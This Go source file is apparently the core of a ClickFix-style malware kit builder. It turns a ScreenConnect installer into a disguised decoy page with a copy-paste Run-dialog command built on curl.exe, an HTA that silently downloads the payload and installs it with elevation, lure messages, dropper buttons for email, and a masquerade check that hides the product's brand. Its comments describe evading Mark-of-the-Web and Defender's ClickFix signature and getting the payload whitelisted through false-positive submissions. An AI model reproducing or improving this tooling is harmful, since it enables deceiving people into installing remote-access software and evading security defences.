// Package kit is the Kit assembly boundary: the one place where a Builder
// operation turns inputs (a local Payload MSI, a Persona, a server base URL)
// into the complete artifact set for one operation: hosted server files,
// Operator-facing text artifacts, hash manifest, and — when JS Dropper is
// enabled — button snippets.
//
// Documented output paths: CLI examples, including trailing-separator `-out`
// forms, live in docs/pinning.md and docs/persona-packs.md.
//
// This boundary is the only automated test seam (spec #1): tests observe what
// lands on disk, never how it got there. The GUI (ADR-0006) is a thin
// shell over Build.
package kit

import (
	"encoding/json"
	"fmt"
	"html"
	"io/fs"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/rockss111/singnedbuilder/internal/persona"
)

// Request is one Builder operation's inputs.
type Request struct {
	// PayloadPath is a local file: the ScreenConnect client MSI to pin.
	// Exactly one of PayloadPath / PayloadURL must be set (issue #6).
	PayloadPath string
	// PayloadURL is the URL to fetch the Payload from. The bytes are fetched
	// once, pinned into the persistent store at StoreDir, and reused
	// byte-exact on every subsequent build (ADR-0003). Republish after tenant
	// configuration changes is explicit: set Republish.
	PayloadURL string
	// StoreDir is the persistent payload store directory. Required with
	// PayloadURL; ignored with PayloadPath.
	StoreDir string
	// Republish forces a re-pin from the source even when the store already
	// holds a pin — the explicit, documented operator step for a changed
	// tenant configuration (issue #6, ADR-0003). Never set it automatically.
	Republish bool
	// Persona selects which built-in Persona pack dresses the Kit. Exactly
	// one of Persona / PackDir must be set; PackDir is the Operator override
	// (issue #5): a pack directory supplied in place of any built-in.
	Persona string
	// PackDir points at an Operator-supplied pack directory, validated at
	// this boundary exactly like a built-in pack.
	PackDir string
	// ServerBaseURL is where the Operator will host site/ (no trailing slash).
	ServerBaseURL string
	// OutDir is the Kit directory to create. A successful build replaces any
	// existing Kit at that path completely with the validated staged Kit.
	OutDir string
	// TenantStrings are operator-supplied strings (e.g., the tenant host) that
	// must never appear in Target-visible text.
	TenantStrings []string
	// JSDropper enables the opt-in standalone encrypted JS Dropper artifact
	// (ADR-0007, ADR-0008; issue #16). Off by default: disabled builds emit
	// exactly the existing artifact set and upload list.
	JSDropper bool
}

// Result reports what the boundary produced; tests and the GUI read the
// filesystem, so this exists mainly for operator-facing summaries.
type Result struct {
	KitDir        string
	PayloadSHA256 string
	ServerFiles   []string
	// OperatorFiles lists enabled Operator-facing artifacts (route-a/b button
	// snippets) that are not hosted server files and are excluded from
	// ServerFiles/manifest. Empty on disabled builds.
	OperatorFiles []string
	// PinnedAt is when the Payload was pinned into the store (UTC). Zero for
	// local-file builds, which pin no persistent copy.
	PinnedAt time.Time
}

// Build assembles the complete Kit: Decoy page, Install command, Persona
// installer, pinned Payload copy, hash manifest, and Lure messages. With
// JSDropper enabled it additively emits the hosted standalone encrypted JS
// Dropper (ADR-0007), hosted Continue page, and Kit-root Operator button
// snippets (ADR-0008); disabled builds emit exactly the baseline artifact set.
func Build(req Request) (*Result, error) {
	var pack *persona.Pack
	switch {
	case req.PackDir != "" && req.Persona != "":
		return nil, fmt.Errorf("use exactly one of Persona and PackDir, not both")
	case req.PackDir != "":
		var err error
		pack, err = persona.LoadDir(req.PackDir)
		if err != nil {
			return nil, err
		}
	case req.Persona != "":
		var err error
		pack, err = persona.Load(req.Persona)
		if err != nil {
			return nil, err
		}
	default:
		return nil, fmt.Errorf("Persona or PackDir is required")
	}
	if req.ServerBaseURL == "" {
		return nil, fmt.Errorf("ServerBaseURL is required")
	}
	if req.OutDir == "" {
		return nil, fmt.Errorf("OutDir is required")
	}
	base := strings.TrimRight(req.ServerBaseURL, "/")

	// Payload first: a broken source must fail before anything is promised.
	payload, err := resolvePayload(req)
	if err != nil {
		return nil, err
	}

	outDir := filepath.Clean(req.OutDir)
	absOutDir, err := filepath.Abs(outDir)
	if err != nil {
		return nil, fmt.Errorf("resolving kit output directory: %w", err)
	}
	parentDir := filepath.Dir(absOutDir)
	missingParents, err := missingParentDirs(parentDir)
	if err != nil {
		return nil, fmt.Errorf("checking kit parent directories: %w", err)
	}
	if err := os.MkdirAll(parentDir, 0o755); err != nil {
		removeEmptyDirs(missingParents)
		return nil, fmt.Errorf("creating kit parent directory: %w", err)
	}
	stageDir, err := os.MkdirTemp(parentDir, ".kit-staging-")
	if err != nil {
		removeEmptyDirs(missingParents)
		return nil, fmt.Errorf("creating staged kit directory: %w", err)
	}
	defer func() {
		if stageDir != "" {
			_ = os.RemoveAll(stageDir)
			removeEmptyDirs(missingParents)
		}
	}()
	if err := os.Chmod(stageDir, 0o755); err != nil {
		return nil, fmt.Errorf("setting staged kit directory mode: %w", err)
	}

	siteDir := filepath.Join(stageDir, "site")
	if err := os.MkdirAll(siteDir, 0o755); err != nil {
		return nil, fmt.Errorf("creating kit directory: %w", err)
	}
	if err := os.WriteFile(filepath.Join(siteDir, pack.PayloadFile), payload.data, 0o644); err != nil {
		return nil, fmt.Errorf("writing pinned payload copy: %w", err)
	}
	installCmd := installCommand(base, pack.InstallerFile)

	serverFiles := pack.ServerFiles
	var operatorFiles []string
	artifacts := []artifact{
		{path: filepath.Join(siteDir, "index.html"), body: decoyPage(pack, base, installCmd)},
		{path: filepath.Join(siteDir, pack.InstallerFile), body: personaInstaller(pack, base)},
		{path: filepath.Join(siteDir, pack.IconFile), body: string(pack.IconData)},
		{path: filepath.Join(stageDir, "install-command.txt"), body: installCmd + "\n"},
		{path: filepath.Join(stageDir, "lure-setup-completion.txt"), body: pack.Lures["setup-completion"] + "\n"},
		{path: filepath.Join(stageDir, "lure-verify-to-continue.txt"), body: pack.Lures["verify-to-continue"] + "\n"},
		{path: filepath.Join(stageDir, "microsoft-submission.txt"), body: submissionSteps(payload.sha256, !payload.pinnedAt.IsZero())},
	}
	if req.JSDropper {
		jsStem, jsName, continueName := dropperFileNames(pack)
		jsBody, err := jsDropperArtifact(jsStem, payload)
		if err != nil {
			return nil, err
		}
		serverFiles = append(append([]string(nil), pack.ServerFiles...), jsName, continueName)
		artifacts = append(artifacts,
			artifact{path: filepath.Join(siteDir, jsName), body: jsBody},
			artifact{path: filepath.Join(siteDir, continueName), body: continuePage(pack, routeBCommand(base, jsName))},
		)
		routeAURL := base + "/" + jsName
		routeBPageURL := base + "/" + continueName
		artifacts = append(artifacts,
			artifact{path: filepath.Join(stageDir, buttonWebpageAFile), body: buttonSnippet(routeAURL, "Route (a) webpage button: paste into a webpage body")},
			artifact{path: filepath.Join(stageDir, buttonEmailAFile), body: buttonSnippet(routeAURL, "Route (a) email button: paste into an email body (email clients strip scripts)")},
			artifact{path: filepath.Join(stageDir, buttonWebpageBFile), body: buttonSnippet(routeBPageURL, "Route (b) webpage button: paste into a webpage body")},
			artifact{path: filepath.Join(stageDir, buttonEmailBFile), body: buttonSnippet(routeBPageURL, "Route (b) email button: paste into an email body (links to the hosted Continue page)")},
		)
		operatorFiles = []string{buttonWebpageAFile, buttonEmailAFile, buttonWebpageBFile, buttonEmailBFile}
	}
	for _, a := range artifacts {
		if err := os.MkdirAll(filepath.Dir(a.path), 0o755); err != nil {
			return nil, fmt.Errorf("creating %s: %w", filepath.Dir(a.path), err)
		}
		if err := os.WriteFile(a.path, []byte(a.body), 0o644); err != nil {
			return nil, fmt.Errorf("writing %s: %w", a.path, err)
		}
	}

	// Masquerade check at the boundary itself: if any Target-visible text we
	// just wrote leaks the payload's brand or the tenant — including the
	// Continue page and button/snippet labels — the Kit is rejected rather
	// than shipped quietly broken (user stories 3 and 11).
	if err := checkForbidden(stageDir, append([]string{"screenconnect"}, req.TenantStrings...)); err != nil {
		return nil, err
	}

	manifest := manifest{
		PayloadSHA256:   payload.sha256,
		PayloadBytes:    int64(len(payload.data)),
		PayloadPinnedAt: payload.pinnedAt,
		ServerFiles:     serverFiles,
		ServerBaseURL:   base,
	}
	raw, err := json.MarshalIndent(manifest, "", "  ")
	if err != nil {
		return nil, fmt.Errorf("encoding manifest: %w", err)
	}
	if err := os.WriteFile(filepath.Join(stageDir, "manifest.json"), append(raw, '\n'), 0o644); err != nil {
		return nil, fmt.Errorf("writing manifest: %w", err)
	}

	if err := commitStagedKit(stageDir, absOutDir); err != nil {
		return nil, fmt.Errorf("committing staged kit output: %w", err)
	}
	stageDir = ""

	return &Result{KitDir: outDir, PayloadSHA256: payload.sha256, ServerFiles: serverFiles,
		OperatorFiles: operatorFiles, PinnedAt: payload.pinnedAt}, nil
}

// missingParentDirs returns the ancestors of dir that do not exist yet, leaf
// first. Only these directories may be removed if the build fails and must
// not leave parent-directory residue; pre-existing ancestors are preserved.
func missingParentDirs(dir string) ([]string, error) {
	var missing []string
	for cur := dir; ; {
		_, err := os.Lstat(cur)
		if err == nil {
			return missing, nil
		}
		if !os.IsNotExist(err) {
			return nil, err
		}
		missing = append(missing, cur)
		parent := filepath.Dir(cur)
		if parent == cur {
			return missing, nil
		}
		cur = parent
	}
}

// removeEmptyDirs removes the recorded directories if they are still empty,
// leaf first. Existing or non-empty ancestors fail harmlessly.
func removeEmptyDirs(dirs []string) {
	for _, dir := range dirs {
		_ = os.Remove(dir)
	}
}

// commitStagedKit installs a validated staged Kit at outDir. When outDir
// already exists it is moved aside first so a failed install can put the prior
// Kit back intact; otherwise the staged directory is renamed directly into
// place. backup is removed only after the new Kit is committed.
func commitStagedKit(stageDir, outDir string) error {
	info, err := os.Lstat(outDir)
	if err != nil {
		if os.IsNotExist(err) {
			return os.Rename(stageDir, outDir)
		}
		return err
	}
	if !info.IsDir() {
		return fmt.Errorf("kit output path is not a directory: %s", outDir)
	}
	backup := stageDir + ".previous"
	if err := os.Rename(outDir, backup); err != nil {
		return fmt.Errorf("moving previous kit aside: %w", err)
	}
	if err := os.Rename(stageDir, outDir); err != nil {
		if rollbackErr := os.Rename(backup, outDir); rollbackErr != nil {
			return fmt.Errorf("installing staged kit: %w (rollback previous kit failed: %v)", err, rollbackErr)
		}
		return fmt.Errorf("installing staged kit: %w", err)
	}
	// The new Kit is committed; removing the replaced copy is best-effort
	// cleanup and must not turn a successful commit into an error.
	_ = os.RemoveAll(backup)
	return nil
}

// artifact is one staged output file path and its complete contents.
type artifact struct {
	path string
	body string
}

type manifest struct {
	PayloadSHA256   string    `json:"payloadSHA256"`
	PayloadBytes    int64     `json:"payloadBytes"`
	PayloadPinnedAt time.Time `json:"payloadPinnedAt,omitempty"`
	ServerFiles     []string  `json:"serverFiles"`
	ServerBaseURL   string    `json:"serverBaseURL"`
}

func isMSI(magic []byte) bool {
	ole := []byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1}
	for i, b := range ole {
		if magic[i] != b {
			return false
		}
	}
	return true
}

// installCommand is the single line the Target pastes. It fetches the Persona
// installer with curl.exe — one of the fetchers the Windows 10 battery
// validated as MOTW-free (evidence-win10-20261211-01.md) — and launches the
// downloaded HTA through its file association. bitsadmin is excluded: the
// battery disqualified it. The Win+R Run dialog does not interpret shell
// chaining itself, so cmd.exe /c is required for the fetch && launch chain
// (measured on Windows 10, issue #22). The launch names only the downloaded
// .hta file, not mshta.exe, because Defender's ClickFix command-line signature
// (measured on Windows 11, issue #23) blocks cmd.exe /c lines carrying both
// curl.exe and mshta.exe.
func installCommand(base, installerFile string) string {
	path := "%TEMP%\\" + installerFile
	return "cmd.exe /c curl.exe -fsSL -o \"" + path + "\" \"" + base + "/" + installerFile +
		"\" && start \"\" \"" + path + "\""
}

// decoyPage renders the Decoy: persona-branded instructions with a one-click
// copy action for the Install command (ADR-0002; user story 20). It carries
// no payload bytes and starts nothing on its own.
func decoyPage(p *persona.Pack, base, installCmd string) string {
	e := html.EscapeString
	return fmt.Sprintf(`<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>%s</title>
<link rel="icon" href="%s">
<style>
  body { font-family: "Segoe UI", sans-serif; margin: 40px auto; max-width: 640px; color: #222; }
  h1 { color: #b00; }
  .cmd { background: #f3f3f3; border: 1px solid #ccc; padding: 10px; font-family: Consolas, monospace;
         font-size: 13px; word-break: break-all; }
  button { margin-top: 10px; padding: 8px 16px; }
</style>
</head>
<body>
<h1>%s</h1>
<p>%s</p>
<ol>
  <li>Copy the line below.</li>
  <li>Paste it into the Run dialog (press the Windows key and R together) and press Enter.</li>
</ol>
<div class="cmd" id="cmd">%s</div>
<button type="button" onclick="copyCmd()">Copy</button>
<p id="copied" hidden>Copied.</p>
<script>
function copyCmd() {
  var text = document.getElementById('cmd').textContent;
  if (navigator.clipboard && navigator.clipboard.writeText) {
    navigator.clipboard.writeText(text);
  } else {
    var ta = document.createElement('textarea');
    ta.value = text;
    document.body.appendChild(ta);
    ta.select();
    document.execCommand('copy');
    document.body.removeChild(ta);
  }
  document.getElementById('copied').hidden = false;
}
</script>
</body>
</html>
`, e(p.DecoyText.Title), e(p.IconFile), e(p.DecoyText.Heading), e(p.DecoyText.Description), e(installCmd))
}

// personaInstaller renders the Persona installer as an HTML Application: it
// presents the persona-branded UI, downloads the pinned Payload with a
// battery-validated MOTW-free fetcher (.NET WebClient via PowerShell), and
// installs it silently with msiexec. If the download fails it shows a
// plausible generic failure state instead of a dead window (user story 23).
//
// Format caveat: the HTA shape is the harness candidate for this artifact;
// its gate behavior was measured in the #9 release-gate runs — see
// harness/evidence/runs/evidence-win10-20261212-01.md and
// evidence-win11-20261212-01.md.
func personaInstaller(p *persona.Pack, base string) string {
	e := html.EscapeString
	payloadURL := base + "/" + p.PayloadFile
	downloadCmd := fmt.Sprintf(
		`powershell.exe -NoProfile -NonInteractive -Command "(New-Object Net.WebClient).DownloadFile('%s', [IO.Path]::Combine($env:TEMP, '%s'))"`,
		payloadURL, p.PayloadFile)
	// Three fixes measured in the #9 release-gate run (Win10 19045, real VM):
	//  1. An inline comma array after -ArgumentList fails to bind when
	//     powershell.exe parses the command via -Command on Windows PowerShell
	//     5.1; bind an array variable instead.
	//  2. Without -Verb RunAs, a medium-IL launch (the realistic target
	//     context: a terminal on the user's desktop) is never elevated, and
	//     /quiet suppresses any consent UI, so the per-machine install dies
	//     with Error 1925. -Verb RunAs requests elevation exactly once
	//     (the consent UI itself may be auto-approved in admin sessions —
	//     measured on Win11 audit mode, see evidence-win11-20261212-01.md).
	//  3. The HTA renders in Trident quirks mode, where the HTML5 hidden
	//     attribute is not honoured: states must be toggled via inline style
	//     so progress/done/failed stay mutually exclusive.
	installCmdPS := fmt.Sprintf(
		`powershell.exe -NoProfile -NonInteractive -Command "$a = @('/i', [IO.Path]::Combine($env:TEMP, '%s'), '/quiet', '/norestart'); $p = Start-Process msiexec -Verb RunAs -ArgumentList $a -Wait -PassThru; Exit $p.ExitCode"`,
		p.PayloadFile)
	return fmt.Sprintf(`<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<hta:application id="oApp" applicationname="%s" borderstyle="dialog" caption="no"
  sysmenu="no" maximizeminimize="no" scroll="no" scrollbars="no" selection="no"
  contextmenu="no" windowstate="normal" resizeheight="0" resizeWidth="0">
<title>%s</title>
<style>
  body { font-family: "Segoe UI", sans-serif; margin: 0; background: #f3f3f3; }
  header { background: #b00; color: #fff; padding: 14px 20px; font-size: 18px; }
  main { padding: 24px; }
</style>
</head>
<body>
<header>%s</header>
<main>
  <p id="status">%s</p>
  <p id="done" style="display:none">%s</p>
  <p id="failed" style="display:none">%s</p>
</main>
<script>
(function () {
  function show(id) { document.getElementById(id).style.display = 'block'; }
  function hide(id) { document.getElementById(id).style.display = 'none'; }
  var sh = new ActiveXObject('WScript.Shell');
  var ok = sh.Run(%s, 0, true);
  if (ok === 0) {
    ok = sh.Run(%s, 0, true);
  }
  if (ok === 0) {
    hide('status');
    show('done');
    setTimeout(function () { window.close(); }, 4000);
  } else {
    hide('status');
    show('failed');
  }
})();
</script>
</body>
</html>
`, e(p.InstallerText.WindowTitle), e(p.InstallerText.WindowTitle),
		e(p.DisplayName), e(p.InstallerText.Progress), e(p.InstallerText.Complete), e(p.InstallerText.Failure),
		strconv.Quote(downloadCmd), strconv.Quote(installCmdPS))
}

// submissionSteps is the Microsoft Security Intelligence submission workflow,
// embedded in every Kit (issue #6, ADR-0003): store-pinned Payload bytes are
// stable, so the submitted hash stays valid — submitting against a churning
// fingerprint would be meaningless. Local-file builds have no persistent pin,
// so their text says exactly that instead of overclaiming (CODING_STANDARDS:
// docs describe what the code enforces). Operator-facing; never ships to the
// Target.
func submissionSteps(sha256Hex string, pinned bool) string {
	pinning := "The Payload in this Kit is pinned: its bytes are stored byte-exact and every\n" +
		"build ships those same bytes, so the hash below stays valid across operations.\n" +
		"Submit it ONCE per pin to accelerate whitelisting."
	if !pinned {
		pinning = "This Kit's Payload came from a local file: this Kit has no persistent pin, and\n" +
			"the hash below is exact for these bytes only. Submit it once per Payload\n" +
			"version — if you rebuild from a changed local file, the hash changes and you\n" +
			"must submit the new one."
	}
	return "Microsoft Security Intelligence submission workflow\n" +
		"==============================================================\n\n" +
		pinning + "\n\nPayload SHA-256: " + sha256Hex + `

Steps:

1. Open the Microsoft Security Intelligence file submission portal:
   https://www.microsoft.com/wdsi/filesubmission
2. Sign in with a Microsoft account.
3. Choose the submission type for reviewing legitimate software that is being
   flagged (e.g., false positive / potentially unwanted app review).
4. Upload the payload file from this Kit's site/ directory (or provide the
   SHA-256 above) and describe it as legitimate remote-administration
   software distributed by your organization.
5. Wait for the review outcome before relying on SmartScreen cleanliness; do
   not assume approval.

If the tenant configuration changes and you republish (see docs/pinning.md),
the payload gets a NEW hash: repeat these steps for the new pin. Never submit
a hash from an older pin.
`
}

// checkForbidden walks the Kit and fails the build if any Target-visible text
// (everything except the pinned Payload bytes, which legitimately embed tenant
// configuration) contains a forbidden string.
func checkForbidden(kitDir string, forbidden []string) error {
	var leaks []string
	err := filepath.WalkDir(kitDir, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		// Binary assets (.msi payload, icon files) are exempt: the masquerade
		// only has to hold for text a human reads. The JS Dropper's ciphertext
		// tokens are exempt separately above (ADR-0007).
		if d.IsDir() || strings.HasSuffix(path, ".msi") || strings.HasSuffix(path, ".ico") || strings.HasSuffix(path, ".png") {
			return nil
		}
		data, err := os.ReadFile(path)
		if err != nil {
			return err
		}
		// ADR-0007: the standalone JS Dropper's AES-256-CBC ciphertext tokens
		// are opaque encrypted copies, exempt like the pinned Payload bytes.
		// The minimal plaintext launcher and every other byte remain scanned.
		if strings.HasSuffix(path, ".js") {
			data = []byte(stripDropperCiphertextTokens(string(data)))
		}
		lower := strings.ToLower(string(data))
		for _, bad := range forbidden {
			if bad == "" {
				continue
			}
			if strings.Contains(lower, strings.ToLower(bad)) {
				rel, _ := filepath.Rel(kitDir, path)
				leaks = append(leaks, fmt.Sprintf("%s contains %q", rel, bad))
			}
		}
		return nil
	})
	if err != nil {
		return fmt.Errorf("scanning kit for forbidden strings: %w", err)
	}
	if len(leaks) > 0 {
		return fmt.Errorf("forbidden strings in Target-visible text:\n  %s", strings.Join(leaks, "\n  "))
	}
	return nil
}
